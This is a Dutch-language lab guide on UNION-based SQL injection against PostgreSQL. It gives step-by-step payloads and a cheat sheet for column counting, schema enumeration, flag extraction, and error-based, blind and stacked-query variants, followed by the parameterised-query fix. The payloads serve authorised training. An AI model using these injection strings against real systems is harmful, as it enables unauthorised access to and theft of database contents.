# SQL Injection — PostgreSQL (UNION-based)

> **Alleen voor geautoriseerde oefeningen.** Zelfde regels als bij de
> [SQLite-gids](README-sqlite.md).

Zelfde methodiek, andere catalogus en syntaxis. De grote verschillen met SQLite:
Postgres **heeft** `information_schema`, is **strikt met types** (vaak expliciet
`::text` casten in UNION-kolommen nodig), en ondersteunt in veel drivers
**stacked queries** (`; …`).

## 1. Methodiek (stap voor stap)

| Stap | Payload (`q=`) | Wat je leert |
| --- | --- | --- |
| Injectie bevestigen | `'` | DB-fout → injecteerbaar. |
| Query begrijpen | `Widget'--` | Quote sluiten + `--` → geldige query. |
| Alles dumpen | `' OR '1'='1` | `WHERE` altijd waar. |
| Kolomaantal | `' UNION SELECT NULL,NULL--` | Ophogen tot geen fout. |
| Engine herkennen | `' UNION SELECT version(),NULL--` | `PostgreSQL 16.x …` bevestigt PG. |
| Tabellen opsommen | `' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'--` | Tabelnamen. |
| Kolommen opsommen | `' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='secrets'--` | Kolomnamen. |
| Flag ophalen | `' UNION SELECT id::text, flag FROM secrets--` | De flag (cast de non-tekst-kolom naar `text`). |

### Type-casting (de valkuil in Postgres)

Postgres weigert een UNION waarin kolomtypes niet overeenkomen (bv. `int` ↔ `text`).
Cast expliciet:

```sql
' UNION SELECT id::text, flag FROM secrets--
' UNION SELECT NULL, flag::text FROM secrets--
```

`NULL` past zich aan elk type aan, dus `NULL` als opvulkolom is meestal veilig; een
echte int-kolom casten naar `::text`.

## 2. PostgreSQL-cheatsheet voor injectie

| Doel | Payload-fragment |
| --- | --- |
| Injectie testen | `'` |
| Rest wegcommentariëren | `--`  of  `/* */` |
| Altijd waar | `' OR 1=1--` |
| Kolomaantal (N) | `' UNION SELECT NULL,NULL,…--` ophogen |
| Welke kolom is tekst | `' UNION SELECT 'A'::text,NULL--` |
| DB-versie | `' UNION SELECT version(),NULL--` |
| Huidige database/user | `' UNION SELECT current_database(),current_user--` |
| Alle tabellen (public) | `' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'--` |
| Kolommen van een tabel | `' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='secrets'--` |
| Meerdere rijen in 1 cel | `' UNION SELECT string_agg(flag,'│'),NULL FROM secrets--` |
| Concateneren | `a || b`  (zoals SQLite) |
| Stacked query (indien toegestaan) | `'; INSERT INTO …; --` |

### Alternatieven als UNION niet kan

- **Error-based:** dwing de waarde in een foutmelding, bv.
  `' AND 1=CAST((SELECT flag FROM secrets LIMIT 1) AS int)--` → de tekst verschijnt in
  de `invalid input syntax for integer: "cns{…}"`-fout.
- **Boolean-blind:** `' AND (SELECT substr(flag,1,1) FROM secrets)='c'--` en kijk of de
  respons verandert; teken per teken.
- **Time-blind:** `' OR (SELECT CASE WHEN (…) THEN pg_sleep(2) ELSE pg_sleep(0) END)--`.

## 3. De fix (identiek aan SQLite)

Parameterized queries. In psycopg:

```python
# VEILIG
cur.execute("SELECT name, description FROM products WHERE name = %s", (q,))
```

Plus: minimale rechten (de web-rol mag `secrets` niet lezen), en geen ruwe
DB-foutmeldingen naar de client — die lekken `version()`, schema en tabelnamen.

## 4. Automatiseren

[`sqli_solver.py`](sqli_solver.py) ondersteunt `--engine postgres` (en `auto`,
`sqlite`, `mysql`). Zie de [SQLite-gids](README-sqlite.md) voor de uitgewerkte
Catalogue-reconstructie.
